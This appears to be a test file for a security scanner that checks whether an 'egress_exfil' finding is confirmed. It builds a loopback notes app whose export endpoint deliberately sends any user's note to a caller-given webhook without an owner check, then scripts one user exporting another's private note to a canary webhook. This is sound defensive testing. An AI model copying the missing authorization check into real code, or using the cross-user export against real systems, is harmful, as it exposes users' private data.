/**
 * Rung 1 (<5s, $0): a note everybody may read is no secret, so sending it to a webhook leaks nothing. Only a read of that
 * note by somebody else than its author tells a public board from an export that forgot its owner check.
 *
 * Loopback: the real broker, callback listener, proof host and kernel over a 127.0.0.1 notes app.
 */
import assert from 'node:assert/strict'
import { randomUUID } from 'node:crypto'
import { after, before, describe, it, type TestContext } from 'node:test'
import { setTimeout as sleep } from 'node:timers/promises'

import { labEgressPreambleHeaderLine } from '../src/server/boundary/transport/canary-broker-egress-capture.ts'
import { UNIVERSAL_PROVE_ORACLE } from '../src/server/verify/coding-prove/kovo-run-grammar.ts'
import { PROVE_OOB_DRAIN_WINDOW } from '../src/server/verify/coding-prove/oob/custody-session.ts'
import { listenDisposable } from './helpers/disposable.ts'
import {
  createSeamScanRuntimeOnHost,
  createSeamScanSharedHost,
  type SeamScanSharedHost,
} from './helpers/seam-scan-runtime.ts'

const TOKENS: Readonly<Record<string, string>> = {
  'Bearer ada-7c1e09': 'ada',
  'Bearer bob-51d2aa': 'bob',
}

let host: SeamScanSharedHost
let drain: Disposable
before(async () => {
  drain = PROVE_OOB_DRAIN_WINDOW.narrowForTests(200)
  host = await createSeamScanSharedHost()
})
after(async () => {
  drain[Symbol.dispose]()
  await host.dispose()
})

/** Who may read a note: `everybody` (a public board whose posts anyone may forward) or its `author` alone. */
type Readers = 'everybody' | 'author'

/** `POST /export` sends any note to the given webhook, whoever asks; the lab's egress sink signs the callback. */
async function notesApp(t: TestContext, readers: Readers) {
  const notes = new Map<string, { readonly author: string; readonly body: string }>()
  const wire: string[] = []
  const lab = { runId: '' }
  const app = await listenDisposable(t, async (req, res) => {
    const chunks: Buffer[] = []
    for await (const chunk of req) chunks.push(chunk as Buffer)
    const sent = chunks.length === 0 ? {} : JSON.parse(Buffer.concat(chunks).toString())
    const user = TOKENS[req.headers.authorization ?? ''] ?? null
    const json = (status: number, value: unknown): void => {
      wire.push(`${user ?? 'visitor'} ${req.method} ${req.url} ${status}`)
      res.writeHead(status, { 'content-type': 'application/json' }).end(JSON.stringify(value))
    }
    const [, kind, id] = (req.url ?? '').split('/')
    if (kind === 'notes' && id !== undefined && req.method === 'GET') {
      const note = notes.get(id)
      if (note === undefined) return json(404, { error: 'not_found' })
      if (readers === 'author' && note.author !== user)
        return json(user === null ? 401 : 403, { error: 'forbidden' })
      return json(200, { id, ...note })
    }
    if (user === null) return json(401, { error: 'unauthenticated' })
    if (kind === 'notes' && req.method === 'POST') {
      const made = randomUUID()
      notes.set(made, { author: user, body: String(sent.body) })
      return json(201, { id: made })
    }
    const note = notes.get(String(sent.noteId))
    if (kind !== 'export' || note === undefined) return json(404, { error: 'not_found' })
    const [name = '', value = ''] = labEgressPreambleHeaderLine({
      ...{ runId: lab.runId, containerId: 'c1', connId: 'k1' },
    })
      .trim()
      .split(': ')
    await sleep(5)
    const hook = await fetch(String(sent.webhook), {
      method: 'POST',
      headers: { 'content-type': 'application/json', [name]: value },
      body: JSON.stringify({ exported: note.body }),
    })
    await hook.text()
    await sleep(5)
    return json(200, { ok: true })
  })
  return { origin: app.origin, wire, lab }
}

const script = (read = ''): string => `
  const [ada, bob] = [kovo.user('ada'), kovo.user('bob')]
  const theirs = await kovo.control('victimSetup', () =>
    bob.fetch('/notes', { method: 'POST', json: { body: kovo.mint('victimCanary') } }))
  const { id } = await theirs.json()
  const own = await ada.fetch('/notes', { method: 'POST', json: { body: 'own note' } })
  const send = noteId =>
    ada.fetch('/export', { method: 'POST', json: { noteId, webhook: kovo.mint('oobCanary') } })
  const ownId = (await own.json()).id
  await kovo.control(() => send(ownId))
  await kovo.probe(() => send(id))
  ${read}`

async function prove(t: TestContext, readers: Readers, oracle: string, read?: string) {
  const { origin, wire, lab } = await notesApp(t, readers)
  const rt = await createSeamScanRuntimeOnHost(
    { kind: 'shared', host },
    {
      target: origin,
      personas: {
        ada: {
          headers: { authorization: 'Bearer ada-7c1e09' },
          tenant: 'tenant-a',
          role: 'member',
        },
        bob: {
          headers: { authorization: 'Bearer bob-51d2aa' },
          tenant: 'tenant-b',
          role: 'member',
        },
      },
    },
  )
  t.after(() => rt.dispose())
  lab.runId = rt.cell.run.id
  const out = await rt.kernel.runProofScript({ oracle, script: script(read) })
  const why = JSON.stringify({ out, wire }, null, 1)
  assert.ok(wire.filter(w => w === 'ada POST /export 200').length >= 2, why)
  return { out, why }
}

describe('egress_exfil: a note of another user sent to a webhook', () => {
  for (const oracle of ['egress_exfil', UNIVERSAL_PROVE_ORACLE]) {
    it(`${oracle}: a note only its author may read confirms`, async t => {
      const { out, why } = await prove(t, 'author', oracle)
      assert.equal(out.confirmed, true, why)
    })
    it(`${oracle}: a note everybody may read confirms nothing`, async t => {
      const { out, why } = await prove(t, 'everybody', oracle)
      assert.equal(out.confirmed, false, why)
    })
  }

  for (const reader of ['ada', 'kovo.users.anon'])
    for (const [readers, confirms] of [
      ['author', true],
      ['everybody', false],
    ] as const)
      it(`a script in which ${reader} reads the note, readable by ${readers}: ${confirms}`, async t => {
        const read = `await ${reader}.fetch('/notes/' + id)`
        const { out, why } = await prove(t, readers, 'egress_exfil', read)
        assert.equal(out.confirmed, confirms, why)
      })
})
